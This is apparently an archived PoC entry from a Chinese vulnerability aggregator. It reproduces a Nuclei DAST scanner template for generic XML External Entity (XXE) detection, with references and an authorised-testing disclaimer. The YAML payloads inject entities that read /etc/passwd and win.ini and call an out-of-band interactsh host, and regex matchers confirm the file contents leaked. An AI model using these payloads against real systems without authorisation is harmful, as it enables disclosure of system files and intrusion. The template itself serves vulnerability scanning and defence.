---
title: 'generic-xxe: Generic XML External Entity - (XXE)'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Generic
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xxe/generic-xxe.yaml
biupoc_url: https://poc.biu.life/ti/2GS4Y1XRhRQDMufvEKMpN6hI0GZ7ohjcxsNw9ryPO7EAV4B5ig5VidPh4o6CdUWIr0OA-A-8hvgYS98hRIdXdWrBWw
references:
- https://portswigger.net/web-security/xxe
- https://christian-schneider.net/blog/generic-xxe-detection/
- https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing
- https://www.invicti.com/learn/xml-external-entity-xxe
- https://www.imperva.com/learn/application-security/xxe-xml-external-entity/
- https://www.yeswehack.com/learn-bug-bounty/xml-external-entity-guide-xxe
- https://brightsec.com/blog/xxe-vulnerability/
- https://www.contrastsecurity.com/security-influencers/xml-xxe-pitfalls-with-jaxb
- https://github.com/ramyardaneshgar/XML-External-Entity-XXE-Exploitation
- https://security.paloaltonetworks.com/CVE-2021-3055
---

# generic-xxe: Generic XML External Entity - (XXE)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2GS4Y1XRhRQDMufvEKMpN6hI0GZ7ohjcxsNw9ryPO7EAV4B5ig5VidPh4o6CdUWIr0OA-A-8hvgYS98hRIdXdWrBWw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Generic
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: generic-xxe

info:
  name: Generic XML External Entity - (XXE)
  author: pwnhxl,AmirHossein Raeisi
  severity: medium
  reference:
    - https://github.com/andresriancho/w3af/blob/master/w3af/plugins/audit/xxe.py
  metadata:
    max-request: 2
  tags: dast,xxe,vuln

variables:
  rletter: "{{rand_base(6,'abc')}}"

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      xxe:
        - '<!DOCTYPE {{rletter}} [ <!ENTITY {{rletter}} SYSTEM "file:///c:/windows/win.ini"> ]><x>&{{rletter}};</x>'
        - '<!DOCTYPE {{rletter}} [ <!ENTITY {{rletter}} SYSTEM "file:////etc/passwd"> ]><x>&{{rletter}};</x>'
        - '<!DOCTYPE {{rletter}} [ <!ENTITY {{rletter}} SYSTEM "http://{{interactsh-url}}"> ]><x>&{{rletter}};</x>'

    fuzzing:
      - part: query
        keys-regex:
          - "(.*?)xml(.*?)"
        fuzz:
          - "{{xxe}}"

      - part: query
        values:
          - "(<!DOCTYPE|<?xml|%3C!DOCTYPE|%3C%3Fxml)(.*?)>"
        fuzz:
          - "{{xxe}}"

    stop-at-first-match: true
    matchers:
      - type: regex
        name: linux
        part: body
        regex:
          - 'root:.*?:[0-9]*:[0-9]*:'

      - type: word
        name: windows
        part: body
        words:
          - 'for 16-bit app support'

      - type: word
        part: interactsh_protocol
        words:
          - "http"
# digest: 4b0a00483046022100bb1129d7c2712905aaefab2d9376b39debc36ddc49296613ed5f7ddeeec36196022100ed2af25b5230c3bbd4a3f4dd2f6064d9f9f9b4a5be2cde420c3ce167645d58eb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_generic-xxe-generic-xml-external-entity-xxe.yaml`](../../pocs/2025/2025_generic-xxe-generic-xml-external-entity-xxe.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xxe/generic-xxe.yaml
- https://portswigger.net/web-security/xxe
- https://christian-schneider.net/blog/generic-xxe-detection/
- https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing
- https://www.invicti.com/learn/xml-external-entity-xxe
- https://www.imperva.com/learn/application-security/xxe-xml-external-entity/
- https://www.yeswehack.com/learn-bug-bounty/xml-external-entity-guide-xxe
- https://brightsec.com/blog/xxe-vulnerability/
- https://www.contrastsecurity.com/security-influencers/xml-xxe-pitfalls-with-jaxb
- https://github.com/ramyardaneshgar/XML-External-Entity-XXE-Exploitation
- https://security.paloaltonetworks.com/CVE-2021-3055
